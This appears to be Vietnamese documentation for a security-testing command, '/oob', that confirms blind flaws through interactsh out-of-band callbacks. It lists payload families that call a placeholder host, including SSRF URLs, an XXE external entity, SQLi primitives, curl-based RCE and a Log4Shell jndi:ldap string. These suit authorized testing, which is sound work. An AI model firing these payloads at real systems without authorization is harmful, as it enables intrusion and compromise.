---
description: "Xác nhận lỗi blind bằng kênh ngoài: tạo payload có dấu riêng và ghép callback interactsh với điểm chèn tương ứng. Hỗ trợ SSRF, XXE, SQLi, RCE, Log4Shell. Cú pháp: /oob --payloads <oob-domain>, /oob --listen hoặc /oob --correlate inter.jsonl --payloads-file p.json."
---

# /oob

Lỗi **blind** không trả kết quả trực tiếp trong response, nên khó biết phép thử có được xử lý hay không. Lệnh này bọc `interactsh-client`: tạo hostname đánh dấu riêng cho từng điểm chèn, nhận tương tác DNS/HTTP/SMTP rồi ghép về đúng payload đã gửi.

> Muốn nghe callback cần cài `interactsh-client`; xem gợi ý bằng `/arsenal interactsh-client`. Hai phần tạo payload và đối chiếu log vẫn chạy ngoại tuyến khi không có client này.

## Cách dùng

```
# 1. Bật listener, in domain OOB và truyền tương tác dạng JSON.
/oob --listen > inter.jsonl

# 2. Tạo payload cho domain đó rồi dùng trong phép thử được phép.
/oob --payloads cXXXX.oast.fun --class ssrf,xxe,sqli

# 3. Ghép callback nhận được với đúng payload.
/oob --correlate inter.jsonl --payloads-file payloads.json
```

Gọi script trực tiếp:

```bash
poirot/tools/oob_listener.py --payloads cXXXX.oast.fun --json > payloads.json
poirot/tools/oob_listener.py --listen > inter.jsonl
poirot/tools/oob_listener.py --correlate inter.jsonl --payloads-file payloads.json
```

## Các nhóm payload

| Nhóm | Ví dụ trong nguồn |
|---|---|
| Blind SSRF | `http://<uid>.<oob>/` và biến thể authority/gopher |
| Blind XXE | `<!ENTITY x SYSTEM "http://<uid>.<oob>/x">`, DTD ngoài |
| Blind SQLi | MSSQL xp_dirtree, MySQL LOAD_FILE, Oracle UTL_HTTP, PostgreSQL COPY…PROGRAM; phụ thuộc quyền DB |
| Blind RCE | curl, thay thế lệnh, backtick, pipe/ping và PowerShell |
| Log4Shell | `${jndi:ldap://<uid>.<oob>/a}` và biến thể lower:j |

## Vì sao cần dấu riêng cho từng phép thử

Hostname như `ssrf-<random>.<oob>` giúp bạn biết callback đến từ lần thử nào thay vì đoán từ thời gian gần nhau. Lưu payload, vị trí chèn, thời điểm gửi và sự kiện nhận để đưa vào báo cáo. Callback chứng minh đúng loại tương tác quan sát được; DNS đơn thuần chưa tự xác nhận đọc dữ liệu nội bộ hoặc thực thi mã. Đánh giá tác động theo chuỗi đã xác minh.
